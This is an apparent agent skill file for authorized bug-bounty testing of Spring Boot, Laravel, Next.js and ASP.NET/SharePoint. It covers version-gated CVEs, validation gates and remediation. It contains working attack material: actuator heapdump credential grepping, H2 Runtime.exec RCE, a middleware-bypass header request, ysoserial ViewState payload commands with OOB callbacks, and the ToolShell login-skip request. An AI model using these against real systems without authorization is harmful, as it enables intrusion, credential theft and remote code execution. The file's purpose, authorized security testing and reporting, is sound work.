---
name: web-framework-bugs
description: >-
  Exploit framework-specific surfaces reached after fingerprinting the stack: Spring
  Boot (Actuator, H2 console, SpEL, Spring4Shell), Laravel (Ignition RCE, Telescope,
  APP_KEY), Next.js (React2Shell and the 2026 RCEs, middleware bypass, /_next/image,
  Server Actions) and
  ASP.NET/IIS (ViewState, machineKey, trace.axd, SharePoint ToolShell), each with
  versions and prerequisites. Use when recon fingerprints one of these stacks.
  Generic injection/SSRF mechanics live in the web-* class skills.
---

# Web Framework-Specific Bugs

Once `recon` fingerprints the stack, each framework has its own high-value,
version-gated surface that the generic class skills don't name. Run `methodology`
first. This skill owns the *framework-specific* play; the underlying mechanics
(SSTI, SSRF, deserialization, IDOR) are cross-referenced to the class skills.

> **Verify the version and prerequisites before claiming a CVE.** Many of these
> are gated on a deploy mode, a debug flag, or a patch level — a matching product
> banner is not proof. Separate "historically vulnerable" from "exploitable here."

---

## Spring Boot / Spring (Java)

**Fingerprint:** Whitelabel Error Page, `X-Application-Context` header, Java stack
traces, `/actuator`. Check base paths `""`, `/actuator`, `/manage`, `/management`.

**Actuator exposure** — enumerate, but require actuator-shaped JSON (Spring returns
200 + a Whitelabel/login page for many paths — status alone is a false positive):
```bash
for ep in env heapdump threaddump mappings beans configprops loggers httptrace shutdown jolokia; do
  ct=$(curl -s -o /dev/null -w '%{content_type}' -H 'Accept: application/json' "$B/actuator/$ep")
  echo "$ct" | grep -qi json && echo "[+] $ep"
done
```
- **`/actuator/heapdump`** → download the `.hprof` and `strings | grep -iE
  'password|secret|AKIA|Bearer|_key'` → plaintext creds/tokens from memory
  (Critical). **`/actuator/env`** → secrets in properties (High). `/actuator/shutdown`
  (POST) = availability. `jolokia` → read MBean system properties / potential RCE.
- **H2 console** (`/h2-console`, default `sa`/empty) → `CREATE ALIAS ... Runtime.exec`
  → RCE (Critical) when the in-memory DB console is exposed.

**SpEL injection** → `#{7*7}`/`${7*7}` reflecting `49` in a user-controlled field
(email templates, `@Value`). `exec()` returns a Process (no visible output) — confirm
RCE via an **OOB** `curl` callback. (Template-engine mechanics → `web-injection`.)

**Spring4Shell (CVE-2022-22965)** — **prerequisites matter:** Spring Framework
`< 5.3.18`/`< 5.2.20`, **JDK 9+**, **deployed as a WAR on Tomcat**. The default
Spring Boot *embedded-jar* deployment is **not** vulnerable. Detect with a benign
`class.module.classLoader.*` binding and an OOB callback before any webshell write.

**Spring Cloud Function SpEL (CVE-2022-22963)** — `spring.cloud.function.routing-expression`
request header → SpEL RCE on affected `spring-cloud-function` (≤3.1.6/3.2.2).

## Laravel (PHP)

**Fingerprint:** `laravel_session` cookie, `Whoops`/Ignition error page on a forced
404, `/storage/` paths, `csrf-token` meta.

**Ignition RCE (CVE-2021-3129)** — **prerequisites:** `APP_DEBUG=true` (Whoops
visible) + `facade/ignition < 2.5.2` (Laravel `< 8.4.2`) + writable
`storage/logs`. Path: `POST /_ignition/execute-solution` with
`MakeViewVariableOptionalSolution` + a `php://filter` chain that poisons
`storage/logs/laravel.log` into a PHP payload (tool: `ambionics/laravel-ignition-rce`,
which builds the PHPGGC chain). Confirm with `id`/OOB, not just a 200 from
`/_ignition/health-check`.
```bash
curl -s "$T/_ignition/health-check"   # endpoint present?
curl -s "$T/nonexistent" | grep -i 'Whoops\|Ignition'   # debug on?
```
**Telescope `/telescope` / Horizon `/horizon`** — if unauthenticated, expose
request/DB/redis logs, env, and failed-job payloads (secrets/PII). **`APP_KEY` leak**
(.env/debug) → decrypt/forge Laravel encrypted cookies → session forgery → ATO
(→ `web-auth-access-control`). It is **RCE** when `SESSION_DRIVER=cookie` or the app calls
`decrypt()` on your input, because `decrypt()` unserializes by default (`phpggc` +
`laravel-crypto-killer`). Also mass assignment via Eloquent `$fillable`
(→ `api-auth-authorization`).

## Next.js (React SSR)

**Fingerprint:** `x-powered-by: Next.js`, `__NEXT_DATA__`, `/_next/static/`; get the
build id: `curl -s $T/ | grep -oP '"buildId":"\K[^"]+'`.

- **RCE: check the version first.** `next.version` in the browser console prints it, and
  `next.appDir` is `true` on the App Router. Six critical RCEs from Vercel's advisories:

  | Bug | Affected `next` → fixed | Only when |
  |---|---|---|
  | **React2Shell** CVE-2025-55182 (Dec 2025) | 15.x and 16.0.x → 15.0.5, 15.1.9, 15.2.6, 15.3.6, 15.4.8, 15.5.7, 16.0.7 | App Router. Not 13.x, stable 14.x, Pages Router or Edge runtime |
  | Image optimizer, AVIF: GHSA-2xp9-vwfh-vxw4 (Aug 2026) | 10.0.0–15.5.23, 16.0.0–16.3.2 → 15.5.24, 16.3.3 | the optimizer processes an AVIF file you control |
  | Windows hosting: CVE-2026-75604 (Aug 2026) | 13.4.0–15.5.23, 16.0.0–16.3.2 → 15.5.24, 16.3.3 | server runs on Windows, without Cache Components |
  | `next/og` images: CVE-2026-94545 (Sep 2026) | 16.2.0–16.3.5 → 16.3.6 | your input is placed inside SVG in `ImageResponse`, Node.js runtime |
  | Image optimizer, SVG: CVE-2026-96889 (Oct 2026) | 10.0.0–15.5.27, 16.0.0–16.4.0 → 15.5.28, 16.4.1 | Linux with glibc and `sharp` older than 0.35.5 |
  | `use cache`: CVE-2026-126187 (Oct 2026) | 16.0.0–16.4.0 → 16.4.1 | a cached function returns several typed arrays (rare) |

  React2Shell also affects other React Server Components frameworks (react-router's RSC mode, waku,
  `@vitejs/plugin-rsc`) through `react-server-dom-*` 19.0.0, 19.1.0, 19.1.1 and 19.2.0. CVE-2025-66478
  is the same bug, rejected as a duplicate.
  ```bash
  # assetnote/react2shell-scanner. --safe-check runs no code on the server.
  python3 scanner.py -u https://target.tld --safe-check
  ```
  The safe check looks for status `500` with `E{"digest"` in the body. Vercel and Netlify block the bug
  at their edge and can answer the same way, so that is not a finding there. Without `--safe-check` the
  tool runs `41*271` on the server and reads `11111` back: use that only if the program allows an RCE
  proof. The image bugs corrupt memory and can crash the site, so report version + configuration, or ask
  first.
- **Middleware bypass (CVE-2025-29927)** — sending the internal
  `x-middleware-subrequest` header makes Next.js **skip middleware** (which often
  enforces auth). Affected `11.1.4`–`12.3.4`, `13.0.0`–`13.5.8`, `14.x < 14.2.25`,
  `15.x < 15.2.3` (fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3). The header value is the
  middleware path repeated up to the recursion depth, e.g. `middleware` ×5 (or
  `src/middleware`; pages-router `pages/_middleware`). Test a protected route with
  and without the header:
  ```bash
  curl -s -o /dev/null -w '%{http_code}' $T/admin
  curl -s -o /dev/null -w '%{http_code}' $T/admin \
    -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
  ```
- **`/_next/image` SSRF** — `?url=` fetch. **False-positive guard:** the optimizer
  only fetches hosts allowed by `images.remotePatterns`; a non-allowed `url` returns
  **400** (normal rejection, not a bypass), and a **200** returns an *optimized
  image*, not the upstream body — **status code never confirms SSRF.** Confirm only
  via an **OOB callback to a unique Collaborator subdomain** (SSRF mechanics →
  `web-server-side`).
- **Server Actions** — enforce auth server-side? Call the action id (`Next-Action`
  header) directly without a session (auth bypass). CVE-2024-34351 is a *Server
  Actions* SSRF via a `Host`-trusting relative redirect (13.4.0–<14.1.1), not an
  image bug.
- **`/_next/data/<buildId>/…json` IDOR** — middleware may not apply; enumerate other
  users' server-side props (→ `web-auth-access-control`). **Debug endpoints**
  (`__nextjs_original-stack-frame`, `__nextjs_launch-editor`) exist **only under
  `next dev`** — a 404 in production is expected; treat only a non-404 as the finding.
- **Cache poisoning and cache leaks** (several CVEs, by version) → `web-cache` §5.

## ASP.NET / IIS (and SharePoint)

**Fingerprint:** `X-AspNet-Version` (classic .NET Framework only), `Server:
Microsoft-IIS`, `ASP.NET_SessionId`/`.ASPXAUTH` cookies, `__VIEWSTATE` in forms.

**ViewState deserialization → RCE** — needs a **known, leaked or default `<machineKey>`**. First
read how the ViewState is protected:

| You see | Meaning | You need |
|---|---|---|
| `__VIEWSTATE` starts with `/wE` | not encrypted, normally signed | `validationKey` (nothing if signing is off) |
| a `__VIEWSTATEENCRYPTED` field is **present** (its value is always empty) | **encrypted**: ASP.NET adds this field only when encryption is on | `validationKey` + `decryptionKey` |
| no such field, and the value does not start with `/wE` | .NET 4.5+ mode, which always encrypts **and** signs | both keys + the page path |

On .NET 4.0 and older the server only checks whether that field is in the request. Remove
`__VIEWSTATEENCRYPTED`, and a payload signed with the `validationKey` alone is accepted.
```bash
# .NET 4.0 and older (legacy): validationKey only
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "nslookup <tag>.OAST" \
  --generator=<__VIEWSTATEGENERATOR> --validationalg=<ALG> --validationkey=<KEY>
# .NET 4.5 and newer: both keys and the real paths
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "nslookup <tag>.OAST" \
  --path="/folder/page.aspx" --apppath="/" --decryptionalg=AES --decryptionkey=<KEY2> \
  --validationalg=<ALG> --validationkey=<KEY>
```
machineKey recovery sources: `web.config` leak (LFI/`.git`), decompiled/sample keys,
or Telerik key leaks. `badsecrets --url <page> --passive-only` tests the page against public
keys. Trigger a 500 via a stale ViewState POST to read the exact
`.NET Framework Version` banner. (Deserialization mechanics → `web-server-side`.)

**Low/Medium disclosure tier (still reportable):** `trace.axd` / `elmah.axd` anonymous
(leaks every request/error + stack traces — High if anonymous); `customErrors
mode="Off"` stack traces; WCF `/*.svc?wsdl` / `?mex` exposing admin contracts.

**SharePoint ToolShell (CVE-2025-53770/53771, on-prem)** — RCE without login on SharePoint 2016,
2019 and Subscription Edition (2013 is out of support). Signals: `SPRequestGuid` and
`MicrosoftSharePointTeamServices` headers (the second one shows the build), `/_layouts/15/` paths.
Fixed builds: 16.0.5513.1001 (2016), 16.0.10417.20037 (2019), 16.0.18526.20508 (Subscription).
The order matters:
1. A `POST` to `/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx` with
   `Referer: /_layouts/SignOut.aspx` skips the login.
2. The body of that request carries the deserialization payload. This is the RCE.
3. Attackers then stole the `machineKey` and forged ViewState to **come back after the patch**. So a
   patched server whose keys were never changed can still be open.

Enterprise/on-prem surface: confirm it's in scope, compare the build number first, ask the program
before sending any `POST`, and never run destructive commands.

---

## Validation gates

| Finding | Proof |
|---|---|
| Actuator heapdump | real credential extracted from the `.hprof` (and it authenticates) |
| SpEL / H2 / Spring4Shell | command output or OOB callback — not just a reflected `49` or a 200 |
| Ignition RCE | `id`/OOB from `/_ignition/execute-solution`, with debug mode confirmed on |
| React2Shell | safe check positive **and** affected version; math result only if the program allows RCE proof |
| other Next.js RCEs | affected version **and** the "only when" condition shown; no crash testing |
| Next.js middleware bypass | protected route returns 200 **only** with the header |
| Next.js image SSRF | OOB callback to a unique Collaborator subdomain |
| ViewState | key confirmed, and a forged ViewState gives an OOB callback |
| ToolShell | build below the fixed one; OOB callback only with the program's OK |

## Remediation (concise)

Disable/secure Actuator (`management.endpoints.web.exposure` minimal, auth-gated),
never expose `/heapdump` or H2 console in prod; patch Spring to ≥5.3.18 and avoid
WAR-on-Tomcat data-binding exposure; set `APP_DEBUG=false` and patch
`facade/ignition`, gate Telescope/Horizon; upgrade Next.js (15.5.28 / 16.4.1 or later closes
all six RCEs above) and rotate its secrets if it was exposed, don't trust
`x-middleware-subrequest`, lock `images.remotePatterns`; encrypt
ViewState + rotate/protect `machineKey`, disable `trace.axd`/`elmah.axd`, patch
SharePoint and apply AMSI/ASP.NET machineKey rotation.

## Handoffs

- SSTI/SSRF/deserialization/upload *mechanics* → `web-injection` / `web-server-side`.
- Leaked key or other foothold, and you want RCE → the map in `web-server-side`.
- Cache deception, cache poisoning and Next.js cache CVEs → `web-cache`.
- IDOR / session-forgery / machineKey→cookie impact → `web-auth-access-control`.
- Stack fingerprinting and spec/endpoint discovery → `recon`.
- Verify-or-kill, OOB gate → `methodology`. Write-up → `reporting`.
